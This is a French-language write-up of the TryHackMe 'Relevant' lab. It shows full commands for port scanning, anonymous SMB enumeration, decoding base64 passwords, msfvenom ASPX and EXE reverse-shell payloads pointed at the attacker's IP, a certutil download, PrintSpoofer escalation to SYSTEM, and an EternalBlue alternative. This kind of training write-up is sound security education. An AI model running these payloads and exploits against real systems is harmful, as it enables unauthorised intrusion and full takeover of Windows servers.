# Relevant — TryHackMe Writeup

**Plateforme :** TryHackMe
**Room :** [Relevant](https://tryhackme.com/room/relevant)
**Difficulté :** Medium
**OS :** Windows Server 2016 (IIS 10.0)
**Type :** Black Box Penetration Test
**Tags :** `SMB` `IIS` `Base64` `msfvenom` `ASPX` `SeImpersonatePrivilege` `PrintSpoofer` `EternalBlue` `CVE-2017-0143`

---

## Kill Chain

| Etape | Technique | Outil |
|---|---|---|
| Recon | Nmap full port scan | `nmap -p- -sV -sC` |
| Enum Web | Gobuster sur port 49663 | `gobuster dir` |
| Enum SMB | Share anonyme `nt4wrksv` | `smbclient` |
| Credentials | Decodage Base64 (passwords.txt) | `base64 -d` |
| Pivot IIS | Share SMB = WebRoot port 49663 | `smbclient put` |
| Foothold | Upload payload ASPX + reverse shell | `msfvenom` + `msfconsole` |
| User flag | Desktop de Bob | `cat user.txt` |
| PrivEsc | SeImpersonatePrivilege -> SYSTEM | `PrintSpoofer.exe` |
| Root flag | Desktop Administrator | `cat root.txt` |

> **Methode alternative :** EternalBlue (CVE-2017-0143) via `nmap --script vuln` + `42315.py`

---

## Phase 1 — Reconnaissance (Nmap)

```bash
export IP=<TARGET_IP>

# Scan complet sur tous les ports
nmap -sV -sC -T4 -p- $IP
```

**Ports ouverts :**
- `80/tcp` — Microsoft IIS 10.0 (page defaut)
- `135/tcp` — MSRPC
- `139/tcp` — NetBIOS
- `445/tcp` — SMB (Windows Server 2016 Standard Evaluation 14393)
- `3389/tcp` — RDP (revele hostname : `RELEVANT`, version : `10.0.14393`)
- `49663/tcp` — **IIS 10.0** (second serveur web — port cle !)
- `49667/tcp`, `49668/tcp`, `49670/tcp` — MSRPC supplementaires

> Le port **49663** est souvent rate si on ne scanne pas tous les ports (`-p-`).

**Verification de vulnerabilites SMB (methode alternative) :**

```bash
nmap -Pn --script vuln -p 80,135,139,445,3389 $IP
# Nmap detecte : CVE-2017-0143 (EternalBlue) -> RCE potentielle
```

---

## Phase 2 — Enumeration Web (Gobuster)

Lancer Gobuster en parallele sur les deux serveurs IIS :

```bash
# Port 80 : rien d interessant (toutes les routes retournent 400)
gobuster dir -u http://$IP:80 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Port 49663 : resultat cle !
gobuster dir -u http://$IP:49663 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# [+] /nt4wrksv (Status: 301) -> http://$IP:49663/nt4wrksv/
```

> Le repertoire `/nt4wrksv` sur le port 49663 correspond exactement au **share SMB** du meme nom.
> Le contenu du share SMB est directement accessible via le navigateur !

Verification :
```bash
curl http://$IP:49663/nt4wrksv/passwords.txt
# [User Passwords - Encoded]
# Qm9iIC0gIVBAJCRXMHJEITEyMw==
# QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk
```

---

## Phase 3 — Enumeration SMB + Decodage des credentials

### Acces anonyme au share nt4wrksv

```bash
# Lister les shares SMB (sans mot de passe)
smbclient -L \\\\$IP\\
# ADMIN$, C$, IPC$, nt4wrksv

# Connexion anonyme au share nt4wrksv
smbclient \\\\$IP\\nt4wrksv
# smb: \> ls
# passwords.txt

smb: \> get passwords.txt
```

### Decodage Base64 des mots de passe

```bash
echo "Qm9iIC0gIVBAJCRXMHJEITEyMw==" | base64 -d
# Bob - !P@$$W0rD!123

echo "QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk" | base64 -d
# Bill - Juw4nnaM4n420696969!$$$
```

> Les credentials de Bob et Bill sont obtenus. Les tentatives d acces aux shares privilegies (ADMIN$, C$) avec ces comptes echouent.

---

## Phase 4 — Foothold (Upload ASPX via SMB -> RCE via IIS)

La decouverte cle : le share SMB `nt4wrksv` est le **WebRoot** du serveur IIS sur le port 49663.
Tout fichier uploade dans le share est directement executable via le navigateur.

### Creer le payload ASPX (reverse shell)

```bash
# Payload Meterpreter x64 au format ASPX (serveur IIS Windows)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<TON_IP_THM> LPORT=4444 -f aspx -o reverse.aspx

# Alternative : payload shell simple
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<TON_IP_THM> LPORT=4444 -f aspx -o reverse.aspx
```

### Upload du payload via SMB

```bash
smbclient \\\\$IP\\nt4wrksv
smb: \> put reverse.aspx
smb: \> ls
# reverse.aspx  -> confirme
```

### Lancer le listener Metasploit

```bash
msfconsole -q
msf6 > use exploit/multi/handler
msf6 > set payload windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST tun0
msf6 > set LPORT 4444
msf6 > run
```

### Declencher le payload

```bash
# Depuis un autre terminal, acceder au fichier ASPX via le navigateur ou curl
curl http://$IP:49663/nt4wrksv/reverse.aspx
```

> Shell Meterpreter obtenu en tant que `iis apppool\defaultapppool`.

---

## Phase 5 — User Flag

```powershell
# Dans le shell meterpreter / cmd
meterpreter > shell
C:\> type C:\Users\Bob\Desktop\user.txt
```

> Flag user recupere sur le Desktop de Bob.

---

## Phase 6 — Privilege Escalation (SeImpersonatePrivilege -> SYSTEM)

### Verification des privileges

```cmd
whoami /all
# Privilege Name                 State
# ===========================    ========
# SeImpersonatePrivilege         Enabled   <- VULNERABLE
# SeCreateGlobalPrivilege        Enabled
```

> `SeImpersonatePrivilege` est active pour le compte `iis apppool\defaultapppool`.
> Ce privilege permet d exploiter **PrintSpoofer** pour usurper le token SYSTEM.

### Telecharger PrintSpoofer

```bash
# Sur Kali : recuperer le binaire pre-compile
wget https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe
# OU depuis https://github.com/dievus/printspoofer

# Lancer un serveur HTTP sur Kali
python3 -m http.server 8080
```

### Upload de PrintSpoofer sur la cible

```powershell
# Methode 1 : via Meterpreter
meterpreter > upload PrintSpoofer64.exe C:\\Windows\\Temp\\PrintSpoofer64.exe

# Methode 2 : via certutil (depuis cmd)
cd C:\Windows\Temp
certutil -urlcache -f http://<TON_IP_THM>:8080/PrintSpoofer64.exe PrintSpoofer64.exe

# Methode 3 : via SMB (uploader dans le share puis acceder via le webroot)
# smbclient : put PrintSpoofer64.exe
# Ensuite curl ou acces direct depuis le shell
```

### Execution de PrintSpoofer

```cmd
cd C:\Windows\Temp
PrintSpoofer64.exe -i -c cmd
# [+] Found privilege: SeImpersonatePrivilege
# [+] Named pipe listening...
# [+] CreateProcessAsUser() OK
# C:\Windows\system32> whoami
# nt authority\system
```

> On est maintenant `NT AUTHORITY\SYSTEM` !

---

## Phase 7 — Root Flag

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

> Flag root recupere sur le Desktop de Administrator.

---

## Methode Alternative — EternalBlue (CVE-2017-0143)

Si le scan Nmap avec `--script vuln` detecte EternalBlue, une methode alternative existe :

```bash
# Recuperer l exploit
searchsploit -m windows/remote/42315.py

# Telecharger la dependance requise
wget https://raw.githubusercontent.com/worawit/MS17-010/master/mysmb.py

# Modifier le script : ajouter les credentials Bob
# USERNAME = 'Bob'
# PASSWORD = '!P@$$W0rD!123'
# Modifier smb_pwn() pour uploader et executer rshell.exe

# Generer le reverse shell
msfvenom -p windows/shell_reverse_tcp LHOST=<TON_IP_THM> LPORT=4444 -f exe > rshell.exe

# Lancer le listener
nc -lvnp 4444

# Executer l exploit
python 42315.py $IP
# Shell obtenu directement en tant qu utilisateur privilegie
```

> Cette methode donne un acces direct sans passer par l etape SMB-to-IIS.

---

## Points Cles a Retenir

- **Toujours scanner tous les ports** (`-p-`) : le port 49663 est souvent manque avec un scan partiel.
- **SMB share = WebRoot IIS** : une mauvaise configuration classique qui permet RCE sans exploit complexe.
- **SeImpersonatePrivilege** est souvent present sur les comptes de service IIS et est systématiquement exploitable avec PrintSpoofer sur Windows Server 2016.
- **Base64** : penser toujours a verifier l encodage des fichiers trouves sur un share.

---

## Recap des Flags

| Flag | Emplacement |
|---|---|
| `user.txt` | `C:\Users\Bob\Desktop\user.txt` |
| `root.txt` | `C:\Users\Administrator\Desktop\root.txt` |

---

## References

- https://www.unchartedinfosec.com/blog/tryhackme-relevant-writeup/
- https://infosecwriteups.com/tryhackme-relevant-ctf-write-up-7705501b73dd
- https://www.linkedin.com/pulse/relevant-tryhackme-write-up-elizeu-das-dores-hw7bf
- https://github.com/rnbochsr/Relevant
- https://github.com/itm4n/PrintSpoofer

---

*Writeup genere le 06/05/2026*
